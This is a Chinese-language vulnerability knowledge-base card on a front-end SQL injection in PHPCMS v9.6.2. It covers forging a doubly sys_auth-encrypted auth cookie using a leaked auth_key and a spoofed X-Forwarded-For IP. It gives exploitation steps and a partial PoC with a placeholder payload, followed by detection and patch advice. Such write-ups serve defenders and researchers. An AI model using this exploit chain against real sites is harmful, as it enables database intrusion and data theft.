---
id: web-generic-sqli-phpcms962-member-auth-cookie-sqli
title: PHPCMS v9.6.2 前台 SQL 注入：伪造 <cookie_pre>auth Cookie（auth_key+ip 派生的 get_auth_key('login') 双层 sys_auth）解出未过滤 userid 进 get_one
type: scenario
domain: web
path: web/generic/sqli
technique: phpcms962-foreground-check-member-auth-cookie-sqli
affected_versions: PHPCMS v9.6.2（v9.6.3 修复）
tags:
- php
- phpcms
- sqli
- cookie
- sys_auth
- auth-key
- ip-spoof
- x-forwarded-for
- code-audit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1294
  verified_at: '2026-12-15T06:47:35+08:00'
  notes: 已对照原文及14张图核对：foreground.class.php check_member()（图10：get_cookie('auth')→get_auth_key('login')→sys_auth DECODE→explode 制表符→get_one 未过滤 userid）、param::get_cookie 默认 auth_key 解密层（图11）、system.php cookie_pre/auth_key（图12）、get_auth_key 与 ip() 可伪造（图13）、v9.6.3 加 userid 的 intval 强转（图14）均与卡片一致；SQLi payload 与触发路由为按原文结构的构造（原文未给完整利用），confidence medium 合理。affected_versions 按原文明示（9.6.2，9.6.3 修复）保持。未实际复现。
url: /docs/web/generic/sqli/web-generic-sqli-phpcms962-member-auth-cookie-sqli/
draft: false
kb_aliases:
- PHPCMS 9.6.2 SQL 注入
- phpcms 前台 SQL 注入
- foreground.class.php check_member
- sys_auth cookie SQL 注入
- get_auth_key('login')
- DpZTI_auth
---

## 一句话结论

PHPCMS v9.6.2 的 `member/classes/foreground.class.php::check_member()` 把 `get_cookie('auth')`（cookie 名 `<cookie_pre>auth`，如 `DpZTI_auth`）先用默认 key（auth_key）`sys_auth(...,'DECODE')` 解一层，再用 `get_auth_key('login')` 解一层，取 `explode("\t")` 的 `$userid` 不经过滤直接进 `$this->db->get_one(array('userid'=>$userid))` 形成前台 SQL 注入；`get_auth_key('login') = md5('login' . md5(pc_base::load_config('system','auth_key') . ip()))`，其中 `auth_key` 用任意文件读取从 `caches/configs/system.php` 取得，`ip()` 可由 `HTTP_CLIENT_IP`/`X_FORWARDED_FOR` 头伪造固定值——因为必须借 9.6.2 文件读取的 Windows 绕过拿 auth_key，该注入严格来说只在 Windows 上可用。v9.6.3 以 `$userid = intval($userid)` 修复。

## 原理

- **注入点**（`phpcms/modules/member/classes/foreground.class.php::check_member()`，图 10）：`$phpcms_auth = param::get_cookie('auth');` → `if($phpcms_auth) { $auth_key = get_auth_key('login'); list($userid, $password) = explode("\t", sys_auth($phpcms_auth, 'DECODE', $auth_key)); $this->memberinfo = $this->db->get_one(array('userid'=>$userid)); }`——解密出的 `$userid` 没有 intval/转义，直接作为 where 条件值进入查询（9.6.2 第 33 行；9.6.3 在其前加 `$userid = intval($userid);` 修复，图 14 diff）。
- **get_cookie 的解密层**（图 11）：`$value = isset($_COOKIE[$var]) ? sys_auth($_COOKIE[$var], 'DECODE') : $default;`，cookie 名 `pc_base::load_config('system','cookie_pre').$var`（system.php `cookie_pre` 如 `DpZTI_` → cookie `DpZTI_auth`）；`sys_auth` 不传 key 时默认用 `pc_base::load_config('system','auth_key')`。所以 cookie 是**两层 sys_auth 加密**：外层 key=get_auth_key('login')，内层 key=auth_key；check_member 先经 get_cookie 解一层，再 `sys_auth(...,'DECODE', $auth_key)` 解出 `userid\tpassword`。
- **$auth_key 可构造**（图 13 `get_auth_key`）：`if($prefix=='login') $pc_auth_key = md5(pc_base::load_config('system','auth_key').ip()); ... $authkey = md5($prefix.$pc_auth_key);` —— 只要知道 auth_key 并固定 ip()。
- **ip() 可伪造**（图 13 下半）：`ip()` 依次取 `getenv('HTTP_CLIENT_IP')`、`getenv('HTTP_X_FORWARDED_FOR')`、`getenv('REMOTE_ADDR')`、`$_SERVER['REMOTE_ADDR']`，最后 `preg_match('/[\d\.]{7,15}/', $ip, $matches)` 返回匹配；攻击者加 `X-Forwarded-For: 1.1.1.1` 即可让 ip() 恒为固定值。
- **auth_key 获取**：`pc_base::load_config('system','auth_key')` 存在 `caches/configs/system.php`（图 12：`'auth_key' => 'UgdAGgyhESGLsak1TDsz'`、`cookie_pre` 等），通过任意文件读取（9.6.1 漏洞，或 9.6.2 的 Windows `%81` 绕过）读出。
- **payload**：把注入串塞进 `$userid`（`userid\tpassword` 的 userid 段，闭合 where 引号），先用 auth_key 做内层 `sys_auth ENCODE`，再用 `get_auth_key('login')` 做外层 `sys_auth ENCODE`（原文「只要将 payload 传给加密函数加密两次即可」），作为 `<cookie_pre>auth` cookie 提交到 `m=member&c=index&a=...` 触发 check_member。
- **Windows 限制**：9.6.2 的任意文件读取只能在 Windows 上用（%81 绕过），故拿 auth_key 这一步使注入链只在 Windows 成立。

## 触发条件

- 目标为 PHPCMS v9.6.2（v9.6.3 已 `intval` 修复），Windows 平台（需要 9.6.2 的 %81 文件读取绕过取 auth_key）或能以其他方式获得 auth_key。
- 能读 `caches/configs/system.php`（auth_key、cookie_pre）——通过 [[web-php-file-inclusion-phpcms961-down-ak-arbitrary-file-read-bypass]]。
- 目标路由 `member` 模块 `index` 控制器可达（触发 check_member 的路由），且请求可带自定义 cookie 与可伪造 `X-Forwarded-For` 等头。
- 未做防 SQLi 的 WAF/转义。

## 利用步骤

1. 用任意文件读取读 `caches/configs/system.php`，取 `auth_key` 与 `cookie_pre`（如 DpZTI_）。
2. 伪造 ip()：请求加 `X-Forwarded-For: 1.1.1.1`（或 HTTP_CLIENT_IP），使其在 www 侧固定。
3. 计算 `$auth_key = md5('login' . md5(auth_key . ip()))`（get_auth_key('login')）。
4. 构造 `$userid` 注入串（闭合 `get_one` 的 where 引用，拼 SQL 注入 payload），连同 `\t` 后的 password 组成明文 `userid\tpassword`。
5. 用 auth_key 内层 `sys_auth(payload, 'ENCODE', auth_key)`，再用 $auth_key 外层 `sys_auth(inner, 'ENCODE', $auth_key)`，得到 cookie 值。
6. 带上 `Cookie: <cookie_pre>auth=<密文>` 访问 `m=member&c=index&a=...`，check_member 解出 `$userid` 进 SQL，触发注入（可结合前台报错/时间盲注）。
7. 验证：v9.6.3 补丁在 `list(...)` 前 `<` 加 `$userid = intval($userid);`（图 14），加上后注入消失。

## PoC

```text
# 1) 取密钥（任意文件读取，见关联卡）
#    caches/configs/system.php 中：'cookie_pre' => 'DpZTI_'、'auth_key' => '<auth_key>'

# 2) 构造双层 sys_auth 加密 cookie
$ip        = '1.1.1.1'                                  # X-Forwarded-For 伪造固定
$auth_key  = md5('login' . md5($auth_key_sys . $ip));   # get_auth_key('login')
$userid    = "1' AND <SQLi payload> -- ";               # 未过滤进入 get_one(array('userid'=>$userid))
$plain     = $userid . "\t" . "x";
$cookie    = sys_auth( sys_auth($plain, 'ENCODE', $auth_key_sys), 'ENCODE', $auth_key );
# 请求：
GET /index.php?m=member&c=index&a=login HTTP/1.1
Host: target
Cookie: DpZTI_auth=<cookie>
X-Forwarded-For: 1.1.1.1
```

说明：原文仅分析到「解密后未过滤直接带入查询」「加密两次」，未给出具体 SQLi 利用 payload（盲注/报错）与最终回显方式，本卡按原文明示的参数结构给出构造要点；`<SQLi payload>` 为占位。

## 变体与关联

- 前置：[[web-php-file-inclusion-phpcms961-down-ak-arbitrary-file-read-bypass]]（PHPCMS v9.6.1/9.6.2 任意文件读取，读 system.php 的 auth_key；9.6.2 需 Windows %81 绕过）。
- 同族手法：加密 cookie 伪造类（如 PHP 序列化签名/弱密钥 cookie 伪造）可参考「auth cookie 伪造」系列卡；PHPCMS 的 `sys_auth` 为可逆加密而非 HMAC，拿到 key 即任意构造。
- 边界：v9.6.3 修复后无效；非 Windows 的 9.6.2 需另有 auth_key 来源才成立；`get_cookie` 两层解密与 `get_auth_key('login')` 的 ip() 值必须严格对齐（同一次请求头一致）。

## 检测与防御

- 检测：`<cookie_pre>auth` cookie 畸形/超长/含非常规字符；请求 `X-Forwarded-For` 异常；member 路由下错误日志/响应时间异常；`get_one` 拼 SQL 报错日志。
- 防御：升级到 v9.6.3 及以后（`$userid = intval($userid)`）；`auth_key` 定期更换且不落可读文件；`ip()` 只信 REMOTE_ADDR 或在反向代理后只取可信头；对传输用 HMAC 替代 sys_auth 可逆加密；WAF 拦截 cookie 中的引号/注释符。
- 修复：对 cookie 解密出的 `$userid`/`$password` 强类型（intval/白名单）；用参数化查询。
